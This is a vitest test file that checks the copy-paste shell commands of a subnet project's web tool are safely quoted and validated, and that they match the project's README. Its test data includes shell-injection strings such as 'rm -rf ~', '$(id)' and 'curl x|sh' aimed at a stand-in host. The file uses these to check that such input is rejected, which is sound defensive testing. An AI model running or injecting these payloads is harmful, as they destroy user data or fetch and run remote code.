import { readFileSync } from "node:fs";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import { TESTNET } from "./deployment";
import { callApiCommand, LOCAL_MINER_COMMAND, TESTNET_MINER } from "./judgeDocs";
import { uvxVerifyCommand, verifyCommand } from "./round";
import { shQuote } from "./shell";

/* The visitor pastes these into a shell, and their values come from documents under audit. */
const KEY = "5DRtzzejJ2YVSa7D4BGjA56WJBSuG2McrRHyMAPJP2chu5Qm";
const INSTALL = 'uvx --from "git+https://github.com/1fakhri/quantsnare#subdirectory=subnet"';
const BAD_KEYS = ['x"; rm -rf ~; echo "', `${KEY}; id`, `${KEY}\nid`, "$(id)", "5Val", ""];

describe("copyable commands", () => {
  it("shQuote: POSIX single quotes, with embedded quotes closed and escaped", () => {
    expect(shQuote("a b")).toBe("'a b'");
    expect(shQuote("a'b")).toBe("'a'\\''b'");
  });

  it("local: no QS_NETWORK, and the document's URL is never echoed", () => {
    for (const network of ["ws://chain:9944", "local", "ws://127.0.0.1:9944/$(id)"]) {
      expect(uvxVerifyCommand(network, 7, KEY)).toBe(`${INSTALL} quantsnare verify --round '7' --validator '${KEY}'`);
    }
  });

  it("test and finney map to hard-coded values", () => {
    for (const network of ["test", "finney"]) {
      expect(uvxVerifyCommand(network, 7, KEY)).toBe(
        `QS_NETWORK='${network}' ${INSTALL} quantsnare verify --round '7' --validator '${KEY}'`,
      );
    }
  });

  it("any other network: no command", () => {
    for (const network of ["ws://evil:9944; curl x|sh", "wss://test.finney.opentensor.ai:443", "test; id", ""]) {
      expect(uvxVerifyCommand(network, 7, KEY)).toBeNull();
    }
  });

  it("a validator key that isn't SS58: no command anywhere", () => {
    for (const bad of BAD_KEYS) {
      expect(verifyCommand(7, bad)).toBeNull();
      expect(uvxVerifyCommand("test", 7, bad)).toBeNull();
      expect(callApiCommand(bad)).toBeNull();
    }
    expect(callApiCommand(KEY)).toContain(`--receiver '${KEY}'`);
  });
});

/** The commands in one README heading's ```sh blocks, in order, without their trailing comments. */
function readmeCommands(heading: string): string[] {
  const readme = readFileSync(join(process.cwd(), "..", "README.md"), "utf8").replace(/\r\n/g, "\n");
  const start = readme.indexOf(`\n${heading}\n`);
  if (start === -1) throw new Error(`README has no heading "${heading}"`);
  const body = readme.slice(start + heading.length + 2);
  const end = body.search(/^#{2,3} /m);
  const section = end === -1 ? body : body.slice(0, end);
  return [...section.matchAll(/^```sh\n([\s\S]*?)^```/gm)].flatMap(([, code]) =>
    code.split("\n").map((l) => l.replace(/\s+#.*$/, "")).filter(Boolean),
  );
}

describe("/judge step 5: the README's miner commands, exactly", () => {
  const testnet = readmeCommands("### On testnet (netuid 803)");
  const local = readmeCommands("### On your own local chain");

  it("testnet: every line is the README's, in its order, on the deployed netuid", () => {
    const shown = [TESTNET_MINER.install, TESTNET_MINER.register, TESTNET_MINER.start].join("\n").split("\n");
    expect(testnet.filter((l) => shown.includes(l))).toEqual(shown);
    expect(TESTNET_MINER.register).toContain(`--netuid ${TESTNET.netuid} `);
    expect(TESTNET_MINER.start).toContain(`QS_NETUID=${TESTNET.netuid} `);
  });

  it("the start block is the README's whole block: no export left out", () => {
    const from = testnet.findIndex((l) => l.startsWith("export QS_NETWORK"));
    const to = testnet.indexOf("uv run quantsnare miner --kind reference");
    expect(from).toBeGreaterThan(-1);
    expect(TESTNET_MINER.start.split("\n")).toEqual(testnet.slice(from, to + 1));
  });

  it("local chain: the README's clone line, then its whole local block", () => {
    expect(LOCAL_MINER_COMMAND.split("\n")).toEqual([testnet[0], ...local]);
    expect(testnet[0]).toMatch(/^git clone /);
  });
});
